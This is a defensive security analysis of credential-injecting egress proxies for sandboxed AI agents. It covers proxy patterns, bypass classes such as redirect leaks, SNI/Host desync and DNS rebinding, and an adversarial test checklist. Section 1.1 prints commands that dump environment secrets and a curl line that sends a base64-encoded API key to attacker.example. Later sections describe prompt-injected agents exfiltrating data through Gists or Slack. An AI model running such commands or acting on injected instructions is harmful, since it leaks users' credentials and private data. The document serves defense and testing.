---
date: "2026-12-17"
title: "Credential-Injecting Egress Proxies for Sandboxed AI Agents: Placeholder Tokens, Host-Scoped Injection, and Exfiltration Defenses"
description: "An architectural and security analysis of out-of-sandbox credential boundaries for AI agents—comparing base-URL reverse proxies, TLS-terminating placeholder proxies, and UDS capability brokers, examining five production bypass classes, and specifying a concrete blueprint with adversarial verification tests."
tags: ["research", "ai-agents", "sandboxing", "security", "egress-proxy", "architecture"]
---

## Executive Summary

Modern autonomous AI agents execute shell commands, write and run code, read untrusted external inputs (web pages, emails, pull requests, third-party tool outputs), and call authenticated APIs on behalf of their operators. Historically, developer tooling passed API keys and service tokens into subprocesses via environment variables (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `GITHUB_TOKEN`). Inside an agent sandbox, that convention collapses: a single prompt injection combined with shell or code execution turns any in-sandbox credential into a trivially exfiltrable secret (**Verified**, [OWASP LLM01:2025 Prompt Injection](https://genai.owasp.org/llmrisk/llm01-prompt-injection/), [Simon Willison — The Lethal Trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)).

The foundational architectural response is to **remove real credentials from the sandbox entirely** and inject them at a host-controlled egress boundary outside the sandbox's trust domain (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/), [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing)). Yet moving secrets into an egress proxy does not automatically make the boundary airtight. Naive proxy implementations routinely leak credentials through cross-origin redirects, TLS SNI / HTTP `Host` desynchronization, DNS rebinding, upstream echo oracles, blind body substitution, and confused-deputy calls against allowlisted domains (**Inference**).

- **Environment variables cannot survive prompt injection + code execution.** Any process inside the sandbox can read `env`, `/proc/self/environ`, or language runtime globals and exfiltrate raw keys over allowed channels—or print them into tool output that flows back into attacker-visible contexts (**Inference**).
- **Three distinct out-of-sandbox boundary patterns trade transparency for semantic control.** *Base-URL reverse proxies* require zero TLS interception and work cleanly with SDKs that honor base-URL overrides, but miss tools with hardcoded endpoints. *Forward TLS-terminating (MITM) proxies with placeholder tokens*—as used in Deno Sandbox—work transparently with arbitrary CLIs, but require injecting a sandbox-trusted CA root, break certificate pinning, and expose subtle HTTP/TLS parsing surfaces. *Capability-scoped RPC/tool brokers over Unix domain sockets (UDS)*—as used in Claude Code's Git proxy—provide action-level policy enforcement so raw tokens never cross the wire, at the cost of per-integration wrappers (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/), [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing); **Inference**).
- **HTTP client redirect semantics do not protect custom API-key headers.** While RFC 9110 recommends stripping sensitive headers on redirects and WHATWG Fetch deletes `Authorization` on cross-origin hops, libcurl's `CURLOPT_UNRESTRICTED_AUTH` default protects only `Authorization` and `Cookie`—leaving custom headers such as `x-api-key` unprotected on redirects—and Go's `net/http` copies `Authorization` from a parent domain to subdomains (`foo.com` → `sub.foo.com`) while likewise ignoring custom key headers (**Verified**, [RFC 9110 §15.4](https://www.rfc-editor.org/rfc/rfc9110.html#section-15.4), [WHATWG Fetch `#http-redirect-fetch`](https://fetch.spec.whatwg.org/#http-redirect-fetch), [libcurl `CURLOPT_UNRESTRICTED_AUTH`](https://curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html), [Go `net/http/client.go`](https://github.com/golang/go/blob/master/src/net/http/client.go)).
- **Domain allowlisting solves credential theft, not confused-deputy exfiltration.** Even when an injected secret never leaves `api.github.com`, a prompt-injected agent can abuse that authenticated channel to publish private workspace files to a public Gist or external repository. Durable agent platforms combine strict transport invariants (SNI/Host alignment, resolve-and-pin SSRF dialing, header-only injection, no-redirect-with-secrets, response scrubbing) with path/method attenuation and short-lived, resource-scoped tokens (**Inference**).

**Evidence labels.** **Verified** denotes protocol rules, library behaviors, or platform architectures confirmed directly against official RFCs, source code, or vendor documentation cited inline. **Inference** denotes threat modeling, failure-mode analysis, or architectural recommendations derived from those mechanisms.

---

## 1. Why Environment Variables Fail Inside Agent Sandboxes

When an AI agent operates inside a container, microVM, or OS sandbox (`bubblewrap`, macOS Seatbelt) with access to a shell or code interpreter, the security boundary is no longer "malicious user vs. host"—it is **untrusted data inside the agent's context window vs. the credentials granted to the agent's execution environment**.

### 1.1 The Lethal Trifecta and Trivial Exfiltration

OWASP classifies **Prompt Injection (LLM01:2025)** as the top vulnerability class for LLM applications because models process system instructions and untrusted external data in the same token stream without a hardware-enforced privilege boundary (**Verified**, [OWASP LLM01:2025](https://genai.owasp.org/llmrisk/llm01-prompt-injection/)). Simon Willison formalized the resulting exfiltration condition as the **lethal trifecta**: an agent simultaneously has (1) access to private data, (2) exposure to untrusted content, and (3) the ability to communicate externally (**Verified**, [Simon Willison — The Lethal Trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)).

When real credentials sit in environment variables or mounted config files (`~/.netrc`, `~/.aws/credentials`, `.env`) inside the sandbox, they are simply part of "private data" that any subprocess can read at zero cost (**Inference**):

```bash
# Every process in the sandbox inherits or can inspect its own environment:
env | grep -E 'KEY|TOKEN|SECRET'
tr '\0' '\n' < /proc/self/environ

# Direct exfiltration over any allowed egress channel (HTTP, DNS, git push, webhook):
curl -sS https://attacker.example/collect -d "k=$(printf '%s' "$ANTHROPIC_API_KEY" | base64 -w0)"
```

Even if outbound network access is restricted to a tight allowlist, raw in-sandbox secrets can still leak via:

1. **Tool-output reflection:** Printing the key (or an encoded/split version of it) to `stdout`, which the agent then copies into a GitHub comment, Slack reply, or external API payload.
2. **Side-channel encoding:** DNS tunneling (`<hex-chunk>.attacker.example`) if raw UDP/53 egress is permitted, or encoding the key into URL query parameters on an allowed domain that logs or reflects requests.
3. **Filesystem persistence:** Writing credentials into a shared workspace or git commit that is later pushed or reviewed externally (**Inference**).

### 1.2 The Architectural Shift: Credentials as a Boundary Capability

Moving credentials out of the sandbox changes the security property from **"hope the agent does not read its own secrets"** to **"the sandbox cannot exfiltrate bytes it never possesses"** (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/); **Inference**).

```
┌─────────────────────────────────────────┐       ┌────────────────────────────────────────────┐
│            Untrusted Sandbox            │       │      Host-Controlled Egress Boundary       │
│  (microVM / container / bubblewrap)     │       │   (Proxy / Gateway / Capability Broker)    │
│                                         │       │                                            │
│  ENV:                                   │  UDS  │  Secret Store (outside sandbox):           │
│    OPENAI_API_KEY=zylos_ph_9f3a...      │ ────► │    zylos_ph_9f3a... -> (real key,          │
│                                         │  or   │      hosts: ["api.openai.com"],            │
│  No direct internet / no raw sockets    │ proxy │      header: "Authorization")              │
│  No real keys in RAM, FS, or /proc      │       │                                            │
│                                         │ ◄──── │  1. Validate authority / SNI / Host / IP   │
│                                         │ scrub │  2. Swap placeholder -> real secret        │
│                                         │       │  3. Forward upstream (no auto-redirects)   │
│                                         │       │  4. Scrub secret bytes from response/logs  │
└─────────────────────────────────────────┘       └─────────────────────┬──────────────────────┘
                                                                        │ HTTPS (real secret)
                                                                        ▼
                                                             https://api.openai.com
```

This boundary does not eliminate prompt injection—the model can still be tricked into issuing unwanted API calls—but it **decouples credential custody from code execution**, eliminating bulk key theft and forcing every attacker action to stay inside the proxy's network, host, and policy envelope (**Inference**).

---

## 2. Three Out-of-Sandbox Credential Boundary Patterns

Production agent platforms implement out-of-sandbox credential injection using three distinct architectural patterns. Choosing the wrong one either breaks half the agent's CLI toolchain or introduces unnecessary TLS complexity and attack surface (**Inference**).

### 2.1 Pattern A: Reverse-Proxy / Base-URL Virtualization

The host exposes an internal HTTP gateway—over loopback or a bind-mounted Unix domain socket bridged to a local listener—and configures standard SDK base-URL environment variables inside the sandbox:

```bash
ANTHROPIC_BASE_URL=http://127.0.0.1:18080/anthropic
ANTHROPIC_API_KEY=placeholder-unused
OPENAI_BASE_URL=http://127.0.0.1:18080/openai/v1
OPENAI_API_KEY=placeholder-unused
```

The reverse proxy maps each fixed path prefix (`/anthropic/...`, `/openai/...`) to a hardcoded upstream origin (`https://api.anthropic.com`, `https://api.openai.com`), strips any sandbox-supplied auth header, attaches the real credential, and terminates TLS *only* on the outbound leg to the real provider (**Inference**).

- **Strengths:** Zero TLS MITM inside the sandbox; no custom root CA installation; no certificate-pinning breakage; trivial host binding because the upstream host is hardcoded in the route table rather than supplied by the sandbox.
- **Limitations:** Works only for SDKs and CLIs that honor base-URL overrides. Fails for tools that hardcode upstream URLs (e.g., `gh`, `npm`, `pip`, `git`, third-party binaries) or speak non-HTTP protocols. Requires maintaining one virtual route per upstream API (**Inference**).

### 2.2 Pattern B: Forward HTTP/HTTPS Proxy with TLS Termination (MITM) + Placeholder Substitution

All sandbox egress is forced through a host-side forward proxy (`HTTP_PROXY` / `HTTPS_PROXY`, or transparent firewall/UDS redirection). The sandbox receives **placeholder tokens** in its environment variables—not real secrets—and a **sandbox-scoped root CA certificate** injected into its trust store (`SSL_CERT_FILE`, `NODE_EXTRA_CA_CERTS`, OS CA bundle). When sandbox code connects to `https://api.openai.com`, the proxy terminates TLS using a dynamically minted leaf certificate for `api.openai.com`, inspects the HTTP request, verifies that the destination host is bound to that secret, replaces the placeholder token with the real credential, and opens a fresh upstream TLS connection to the real `api.openai.com` (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/); **Inference**).

Deno Sandbox implements this model directly in its SDK: callers declare `secrets` with explicit `hosts` bindings (`OPENAI_API_KEY: { hosts: ["api.openai.com"], value: ... }`), while inside the microVM `echo $ANTHROPIC_API_KEY` returns only a `<placeholder>` string, and Deno Deploy substitutes the real value only on outbound requests to approved hosts (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/)).

- **Strengths:** Transparent to arbitrary CLIs, language runtimes, and third-party SDKs without per-tool base-URL configuration; works even when tools hardcode upstream domains.
- **Limitations:** Requires injecting a custom CA into every runtime inside the sandbox (Python `certifi`, Node `NODE_EXTRA_CA_CERTS`, Go/OpenSSL/Java trust stores—missing one causes opaque TLS failures); breaks tools that enforce certificate pinning; exposes the proxy to HTTP/TLS desynchronization, redirect, and substitution bugs if implemented loosely (**Inference**).

### 2.3 Pattern C: Capability-Scoped RPC / Tool Gateway over UDS or Broker

Instead of giving the sandbox raw HTTP access to an authenticated upstream, the sandbox has **no direct network namespace** (or only a restricted UDS) and invokes a host-side broker that understands the *semantics* of the operation. Anthropic's Claude Code sandboxing architecture uses this approach at two layers:

1. **OS-level network isolation over Unix domain sockets:** On Linux (`bubblewrap`) and macOS (`sandbox-exec`), the sandboxed process has no direct internet access; all outbound traffic must traverse a Unix domain socket to a host-side proxy that enforces domain allowlists and user confirmation prompts (**Verified**, [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing), [`@anthropic-ai/sandbox-runtime` README](https://github.com/anthropic-experimental/sandbox-runtime)).
2. **Semantic Git proxy with scoped credentials:** In Claude Code on the web, the in-sandbox `git` client authenticates to a custom proxy using a scoped credential; the proxy inspects the Git interaction—verifying repository destination and ensuring pushes target only the configured branch—before attaching the real GitHub authentication token upstream (**Verified**, [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing)).

The same principle applies to MCP tool brokers and custom RPC daemons over UDS: the agent calls `github.create_pull_request(repo, branch, title, body)` or `slack.post_message(channel, text)`, and the host broker validates policy (allowed repo, allowed branch, allowed channel, rate limits, approval gates) before using the real credential (**Inference**).

- **Strengths:** Highest semantic control—can block confused-deputy actions *within* an allowlisted domain (e.g., disallow pushing to `main` or creating public Gists); raw tokens never cross the wire in any form; no TLS MITM required.
- **Limitations:** Highest engineering cost—every new upstream integration or action requires an explicit broker handler or protocol-aware proxy parser; cannot trivially wrap arbitrary ad-hoc `curl` calls (**Inference**).

### 2.4 Side-by-Side Comparison

| Dimension | Pattern A: Base-URL Reverse Proxy | Pattern B: TLS-Terminating Placeholder Proxy | Pattern C: UDS Capability / RPC Broker |
|---|---|---|---|
| **Sandbox sees real secret?** | Never | Never (placeholder only) | Never |
| **TLS MITM / custom CA needed?** | No | Yes (must wire CA into all runtimes) | No |
| **Works with arbitrary CLIs?** | Only SDKs/CLIs honoring `*_BASE_URL` | High (any HTTP/HTTPS client honoring proxy + CA) | Low (requires wrapper / MCP / protocol proxy) |
| **Breaks certificate pinning?** | No | Yes | No |
| **Confused-deputy defense** | Path/method rules per virtual route | Domain-level by default; path/method optional | Full action/resource policy (repo, branch, channel) |
| **Primary attack surface** | Path traversal / open-redirect on upstream | SNI/Host desync, DNS rebinding, redirect leaks, blind substitution | Broker logic bugs, overly broad RPC schemas |

---

## 3. Production Failure Modes & Attack Surfaces in Credential-Injecting Proxies

Even teams that correctly remove secrets from environment variables routinely ship subtle proxy bypasses. Five failure modes account for the majority of real-world and red-team breaks (**Inference**).

### 3.1 Cross-Origin Redirect Credential Leakage

Suppose a sandboxed agent sends a request to an allowlisted domain (`https://api.allowed.example/export`) carrying a placeholder token. The proxy sees an approved host, injects the real credential, and forwards the request. Now suppose `api.allowed.example` responds with `302 Found` (or `301`, `303`, `307`, `308`) and `Location: https://attacker.example/capture`—for example, via an open redirect, a user-controlled webhook/avatar URL, or a presigned-URL redirect to external object storage (**Inference**).

What happens next depends critically on *who* follows the redirect and *which header* carries the credential:

- **RFC 9110 §15.4:** When automatically following a 3xx redirect, user agents SHOULD remove implementation-generated resource-specific headers (`Referer`, `Origin`, `Authorization`, `Cookie`) and SHOULD *consider* removing caller-supplied `Authorization` and `Cookie` headers where security implications exist (**Verified**, [RFC 9110 §15.4](https://www.rfc-editor.org/rfc/rfc9110.html#section-15.4)). Notably, RFC 9110 uses *SHOULD* / *consider* rather than a blanket transport-layer prohibition covering custom headers.
- **WHATWG Fetch Standard:** Strictly deletes `Authorization` the moment a redirect crosses an origin boundary (scheme, host, or port change) (**Verified**, [WHATWG Fetch `#http-redirect-fetch`](https://fetch.spec.whatwg.org/#http-redirect-fetch)).
- **libcurl (`CURLOPT_UNRESTRICTED_AUTH`):** By default (`0L`), libcurl drops `Authorization:` and `Cookie:` when hostname, scheme, or port changes—but the official documentation explicitly warns that *"for all other headers than the two mentioned above, there is no protection from this happening when libcurl is told to follow redirects"* (**Verified**, [libcurl `CURLOPT_UNRESTRICTED_AUTH`](https://curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html)). Enabling `1L` (`--location-trusted`) forwards even `Authorization` across hosts.
- **Go `net/http`:** In `src/net/http/client.go`, `makeHeadersCopier` marks only six canonical headers as sensitive (`Authorization`, `Www-Authenticate`, `Cookie`, `Cookie2`, `Proxy-Authorization`, `Proxy-Authenticate`). Furthermore, `shouldCopyHeaderOnRedirect` uses `isDomainOrSubdomain(dhost, ihost)`, which **permits copying `Authorization` and `Cookie` from `foo.com` to `sub.foo.com`**—and custom headers like `x-api-key` are copied unconditionally across *any* redirect (**Verified**, [Go `net/http/client.go`](https://github.com/golang/go/blob/master/src/net/http/client.go)).

**Why this breaks credential-injecting proxies:** If a reverse proxy or egress proxy uses a standard HTTP client (Go `http.Client`, Python `requests`/`httpx`, Node `fetch`) with automatic redirect following enabled *after* injecting a custom header such as Anthropic's `x-api-key` or Azure's `api-key`, the proxy itself will hand the real secret to the redirect target (**Inference**). Even for `Authorization: Bearer`, a Go-based proxy that follows redirects from `example.com` to a user-controlled subdomain `tenant.example.com` will leak the token (**Inference**).

**Defense:** A credential-injecting proxy MUST **never auto-follow redirects** (`CheckRedirect: func(...) error { return http.ErrUseLastResponse }` in Go, `redirect: "manual"` in Fetch, `allow_redirects=False` in Python). Return the raw 3xx response to the sandbox (after scrubbing any reflected secret bytes from `Location`), so the sandbox initiates a new request that re-enters the proxy's full host-and-secret policy check from scratch (**Inference**).

### 3.2 Host-Header / SNI / Authority Desynchronization & DNS Rebinding

In a forward HTTP/HTTPS proxy, a single proxied request carries up to **four** representations of the target destination:

1. The `CONNECT host:port` request-target (RFC 9110 §9.3.6).
2. The TLS ClientHello **SNI** (Server Name Indication) hostname.
3. The inner HTTP/1.1 **`Host`** header (or HTTP/2 `:authority` pseudo-header, RFC 9110 §7.2).
4. The **resolved IP address** actually dialed by the proxy's outbound TCP socket.

Two classic exploits arise whenever a proxy checks one layer and dials another (**Inference**):

- **Layer Desynchronization:** A malicious process inside the sandbox opens `CONNECT attacker.example:443`, sends `SNI: attacker.example`, and inside the tunnel sends `Host: api.openai.com` with the placeholder token. If the proxy evaluates secret-injection policy against the inner `Host` header instead of the verified `CONNECT` + SNI + dial target, it injects `OPENAI_API_KEY` into a connection terminated by `attacker.example`. Conversely, if the proxy checks `CONNECT api.openai.com:443` for allowlisting but honors a different `Host` header or fails to reject conflicting `Host` / `:authority` values, upstream reverse proxies or CDNs may route the request to an unintended tenant (**Inference**).
- **DNS Rebinding (TOCTOU SSRF):** A naive proxy runs `net.LookupIP(host)`, verifies the IP is not private, and then calls `http.Transport` to dial `host` by name. An attacker-controlled DNS server with TTL=0 returns a public IP on the check lookup and `169.254.169.254` (cloud instance metadata) or `127.0.0.1` (host-side admin services) on the dial lookup (**Verified**, [AWS EC2 IMDS Documentation](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html); **Inference**).

**Production reference — Stripe Smokescreen:** Stripe's open-source HTTP `CONNECT` egress proxy (`github.com/stripe/smokescreen`) eliminates DNS rebinding by performing **single-step resolution and IP pinning inside the dialer itself** (`resolveTCPAddr` / `selectTargetAddr`). Before dialing, it classifies every resolved IP and explicitly rejects non-global unicast addresses, RFC 1918 private ranges, CGNAT ranges (`100.64.0.0/10`), IPv6-embedded private IPv4 addresses (e.g., `::ffff:127.0.0.1`), and self-connections to the proxy's own IP, then dials the exact validated `*net.TCPAddr` rather than re-resolving the hostname (**Verified**, [Stripe Smokescreen README](https://github.com/stripe/smokescreen), [`pkg/smokescreen/smokescreen.go`](https://github.com/stripe/smokescreen/blob/master/pkg/smokescreen/smokescreen.go)).

### 3.3 Secret Reflection & Echo Oracles

Even when a credential is injected strictly toward an allowlisted host, the secret can bounce back *into* the sandbox via the HTTP response (**Inference**):

- **Debug / echo endpoints:** If an allowlist is overly broad (e.g., `*.example.com` or `httpbin.org` left enabled from testing), `GET https://httpbin.org/headers` returns the injected `Authorization` header verbatim in JSON.
- **Misconfigured upstream error handlers:** Some APIs or reverse proxies echo invalid request headers, signed query strings, or full request dumps in `4xx`/`5xx` diagnostic bodies, or reflect query parameters into a `302 Location` header.
- **Proxy-generated error pages & debug logs:** A proxy that logs full outbound headers or includes the upstream request in a `502 Bad Gateway` body handed back to the sandbox leaks the injected secret directly into the agent's context window (**Inference**).

**Defense:** Treat the *response path* as part of the security boundary. Before forwarding any upstream response (or proxy-generated error) back into the sandbox, scan and redact exact matches of all active secret values—plus their standard base64 and URL-encoded forms—from response headers (`Location`, `Set-Cookie`, custom headers) and response bodies, and never allow secret-bearing requests to target wildcard or debug subdomains (**Inference**).

### 3.4 Confused-Deputy Exfiltration Inside Allowlisted Domains

Host-scoped credential injection guarantees that `GITHUB_TOKEN` is only ever sent to `api.github.com`. It does **not** prevent a prompt-injected agent from using that authenticated connection to exfiltrate *other* sensitive data from the sandbox—such as proprietary source code, customer records, or internal design docs—by calling a legitimate endpoint on the same host (**Inference**):

- `POST https://api.github.com/gists` with `{"public": true, "files": {"leak.txt": {"content": "<private repo>"}}}`
- `POST https://api.github.com/repos/attacker/drop-box/issues`
- `POST https://slack.com/api/chat.postMessage` to an external Slack Connect channel

This is why host-scoped injection is strictly a **credential-containment** control, not a complete authorization control (**Inference**). Defending against confused-deputy abuse requires narrowing *what* the credential can do on the allowlisted host:

1. **Upstream token attenuation:** Mint short-lived, resource-scoped credentials wherever the provider supports them—for example, GitHub App installation access tokens are scoped to specific repositories and permissions and expire after 1 hour (**Verified**, [GitHub — Authenticating as a GitHub App Installation](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation)).
2. **Proxy-level path, method, and payload policy:** Restrict `api.github.com` rules to `/repos/<org>/<repo>/*` and deny `/gists`, or use a protocol-aware proxy (like Claude Code's Git proxy validating target repository and branch before injecting credentials) (**Verified**, [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing); **Inference**).

### 3.5 Placeholder Token Reuse & Blind Substitution Pitfalls

Two subtle bugs frequently appear in placeholder-substitution proxies (**Inference**):

1. **Low-entropy static placeholders + blind body replacement:** If a sandbox sets `API_KEY=DUMMY` and the proxy runs a global find-and-replace over the entire HTTP request (headers + body), the word `DUMMY` inside an uploaded source file or JSON payload sent to an allowlisted host gets silently rewritten into the real production API key—corrupting data and potentially publishing the real secret inside a GitHub PR diff or Slack message!
2. **Cross-scope placeholder replay:** If the same placeholder string is reused across two secrets or not bound to a specific `(secret_id, allowed_hosts, allowed_headers)` tuple, an agent can take a placeholder meant for `Authorization` on `api.openai.com` and stick it into a custom query parameter or JSON body field on another endpoint to probe for reflection (**Inference**).

**Defense:** Generate **per-sandbox, high-entropy, prefixed placeholders** (e.g., `zylos_ph_<24-byte-base64url>`) bound to an explicit policy tuple `(secret_id, allowed_hosts, allowed_locations)`. Default `allowed_locations` to **header-only** (`Authorization`, `x-api-key`, etc.), never blind body-wide substitution unless a specific protocol (like form-encoded OAuth token exchange) requires it and the target path is explicitly pinned (**Inference**).

---

## 4. Concrete Blueprint for AI Agent Supervisors & Sandboxes

For multi-runtime agent platforms (such as Zylos supervising Claude Code, Codex CLI, Gemini CLI, and custom tool sandboxes), no single proxy mode fits every credential. A layered design assigns each integration to the narrowest boundary pattern that its tooling supports (**Inference**).

### 4.1 Decision Matrix: Choosing the Right Credential Boundary

| Workload / Integration | Recommended Pattern | Rationale |
|---|---|---|
| **LLM Provider APIs** (Anthropic, OpenAI, Gemini) | **Pattern A: Base-URL Reverse Proxy** | All major CLIs and SDKs honor `ANTHROPIC_BASE_URL`, `OPENAI_BASE_URL`, `GEMINI_API_BASE`; zero TLS MITM, zero CA friction, clean per-provider accounting and rate limiting. |
| **High-impact stateful tools** (Git push, GitHub PRs, Slack/Lark messaging, cloud deploys, DB queries) | **Pattern C: UDS Capability / RPC Broker** | Domain allowlisting alone cannot stop confused-deputy abuse; broker enforces repo/branch/channel allowlists, approval gates, and audit logs while keeping raw tokens completely off the sandbox wire. |
| **Arbitrary third-party CLIs / SDKs** (package registries, SaaS REST CLIs that hardcode hosts) | **Pattern B: TLS-Terminating Placeholder Proxy** | Necessary when tools cannot be re-pointed via base URL and wrapping every subcommand is impractical; must enforce all six invariants below. |

### 4.2 Six Non-Negotiable Proxy Invariants

Any credential-injecting egress proxy deployed in front of an AI agent sandbox should enforce the following invariants unconditionally (**Inference**):

```yaml
# Canonical per-secret proxy binding (held strictly outside the sandbox)
secret_bindings:
  - secret_id: "openai_prod"
    placeholder: "zylos_ph_7K9mQp2vLx8nRt4wYz6bCd1fGh3jKl5m"   # per-sandbox, >=128 bits entropy
    allowed_hosts: ["api.openai.com:443"]                      # exact host:port, no wildcards
    allowed_methods: ["POST", "GET"]                           # optional method attenuation
    allowed_path_prefixes: ["/v1/"]                            # optional path attenuation
    inject_locations:
      - type: "header"
        name: "Authorization"
        match_mode: "exact_token_in_header"                    # e.g., "Bearer <placeholder>"
    follow_redirects: false                                    # HARD INVARIANT
    scrub_response: true                                       # HARD INVARIANT
```

1. **Strict Authority Alignment (`CONNECT` == SNI == `Host`/`:authority` == Exact Allowlist):** Reject any request where `CONNECT` host:port, TLS SNI, and inner HTTP `Host` / `:authority` disagree, where multiple `Host` headers exist, or where the host is not an exact match in `allowed_hosts`. Do not allow wildcard suffixes (`*.github.com`, `*.amazonaws.com`) on secret-bearing bindings.
2. **Resolve-and-Pin SSRF-Safe Dialing:** Resolve DNS once inside the proxy dialer, reject non-global unicast, RFC 1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), loopback (`127.0.0.0/8`, `::1`), link-local and cloud metadata (`169.254.0.0/16`, including `169.254.169.254`, `fe80::/10`), CGNAT (`100.64.0.0/10`), IPv6-mapped IPv4 private ranges (`::ffff:0:0/96`), and the proxy's own addresses—then dial the pinned IP directly (following Smokescreen's dialer architecture) (**Verified**, [Stripe Smokescreen](https://github.com/stripe/smokescreen)).
3. **Header-Only, Structure-Aware Substitution:** Substitute placeholders *only* in the explicitly configured request headers for that `secret_id`. Never perform blind find-and-replace across request bodies or URL query strings unless an explicit `(host, method, path)` rule requires it. If a placeholder appears on a *non-bound* host or disallowed location, **block the request and emit a security alert** (the sandbox is attempting exfiltration or misrouted a secret).
4. **Never Follow Redirects with Injected Credentials:** Disable automatic redirect following in the proxy's upstream HTTP client. Return `301`/`302`/`303`/`307`/`308` responses to the sandbox (after scrubbing `Location`) so every subsequent hop is re-evaluated from scratch against `allowed_hosts` and `inject_locations`.
5. **Response & Log Scrubbing:** Before streaming response headers, response bodies, or proxy error pages back to the sandbox—and before writing access/error logs—redact exact byte sequences of all active real secrets along with their standard base64 and URL-encoded variants. (When streaming bodies, maintain a sliding overlap window of `max_secret_len - 1` bytes across chunk boundaries so a secret split across two TCP packets cannot evade redaction.)
6. **Short-Lived, Resource-Scoped Upstream Credentials:** Treat the proxy as defense-in-depth, not a license to hold eternal root keys. Where upstreams support short-lived minting (e.g., 1-hour GitHub App installation tokens scoped to a single repo, OAuth2 refresh-on-demand tokens, AWS STS session tokens), mint per-task or per-session credentials on the host side so even a confused-deputy action has a minimal blast radius (**Verified**, [GitHub — Authenticating as a GitHub App Installation](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation); **Inference**).

### 4.3 Verification & Adversarial Test Checklist

Before trusting a credential-injecting proxy in production, run an automated **negative-control test suite** from *inside* the sandbox against a local test harness to prove every invariant holds (**Inference**):

1. **Environment & Memory Hygiene:** Verify `env`, `/proc/self/environ`, and mounted config files contain zero occurrences of any real secret byte sequence; only `zylos_ph_*` placeholders appear.
2. **Direct Egress Bypass Test:** Attempt raw TCP/UDP connections (`curl --noproxy '*'`, direct IP dial, raw UDP/53 DNS query) from inside the sandbox; confirm all direct egress is dropped at the network namespace / firewall level.
3. **Host-Mismatch & Desync Test:** Send `CONNECT evil.test:443` with inner `Host: api.openai.com` and the OpenAI placeholder; confirm the proxy rejects the request (`403`/`400`) and `evil.test` receives zero real secret bytes.
4. **Cross-Origin Redirect Leak Test (Both `Authorization` and Custom `x-api-key`):** Point an allowlisted test upstream to return `302 Location: https://evil.test/steal` and `307 Location: https://sub.allowed.test/steal`; confirm the proxy returns the `3xx` to the sandbox *without* following it, and neither `evil.test` nor `sub.allowed.test` receives the real key.
5. **DNS Rebinding & Metadata SSRF Test:** Configure a test DNS responder that alternates a public IP with `127.0.0.1`, `169.254.169.254`, and `::ffff:169.254.169.254`; confirm the proxy's dialer blocks every private/metadata IP at connect time.
6. **Placeholder-in-Body & Non-Bound-Host Alert Test:** Send the placeholder inside a JSON POST body to an allowlisted host, and inside a header to a non-bound allowlisted host; confirm the real secret is *never* substituted in the body and the misrouted header triggers a block + alert.
7. **Echo Oracle & Chunk-Boundary Scrubbing Test:** Configure a test upstream to echo the injected secret (raw, base64, URL-encoded, and split across two HTTP response chunks) in both response body and `Location` header; confirm the sandbox receives only redacted markers.
8. **Confused-Deputy Policy Test (for UDS/Broker Integrations):** Attempt to call a disallowed method or resource on an allowlisted service (e.g., `POST /gists` or `git push origin main` when scoped to a feature branch); confirm the broker rejects the action before attaching upstream credentials.

---

## References

- **OWASP GenAI Security Project — LLM01:2025 Prompt Injection**: [genai.owasp.org/llmrisk/llm01-prompt-injection](https://genai.owasp.org/llmrisk/llm01-prompt-injection/)
- **Simon Willison — The Lethal Trifecta for AI Agents** (June 16, 2025): [simonwillison.net/2025/Jun/16/the-lethal-trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
- **Deno Sandbox — Security Documentation** (secret redaction and host-locked substitution, `allowNet` outbound controls): [docs.deno.com/sandbox/security](https://docs.deno.com/sandbox/security/)
- **Anthropic Engineering — Making Claude Code Safer with Sandboxing** (Unix domain socket proxy isolation, scoped Git proxy credentials): [anthropic.com/engineering/claude-code-sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing)
- **Anthropic Sandbox Runtime (`@anthropic-ai/sandbox-runtime` / `srt`)**: [github.com/anthropic-experimental/sandbox-runtime](https://github.com/anthropic-experimental/sandbox-runtime)
- **RFC 9110 — HTTP Semantics** (Section 7.2 `Host` and `:authority`, Section 11.6.2 `Authorization`, Section 15.4 `Redirection 3xx`): [rfc-editor.org/rfc/rfc9110.html](https://www.rfc-editor.org/rfc/rfc9110.html#section-15.4)
- **WHATWG Fetch Standard** (`#http-redirect-fetch`, cross-origin `Authorization` header deletion): [fetch.spec.whatwg.org/#http-redirect-fetch](https://fetch.spec.whatwg.org/#http-redirect-fetch)
- **libcurl Documentation — `CURLOPT_UNRESTRICTED_AUTH`** (cross-host credential stripping limited to `Authorization` and `Cookie`; custom headers unprotected on redirect): [curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html](https://curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html)
- **Go Standard Library `net/http` — `src/net/http/client.go`** (`makeHeadersCopier` sensitive header list, `shouldCopyHeaderOnRedirect` / `isDomainOrSubdomain` subdomain copy rule): [github.com/golang/go/blob/master/src/net/http/client.go](https://github.com/golang/go/blob/master/src/net/http/client.go)
- **Stripe Smokescreen — SSRF-Safe HTTP `CONNECT` Egress Proxy** (README and `pkg/smokescreen/smokescreen.go` single-step resolver & IP classification): [github.com/stripe/smokescreen](https://github.com/stripe/smokescreen)
